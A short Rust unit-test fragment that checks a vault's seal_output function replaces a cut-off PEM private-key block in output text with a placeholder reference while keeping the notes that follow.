    let cut_off = format!("-----BEGIN PRIVATE KEY-----\n{line}\n{line}\nthen some notes");
    let (sealed, _) = vault.seal_output("s", &cut_off);
    assert_eq!(sealed, "{{ICY_REF:private_key_01}}\nthen some notes");
}
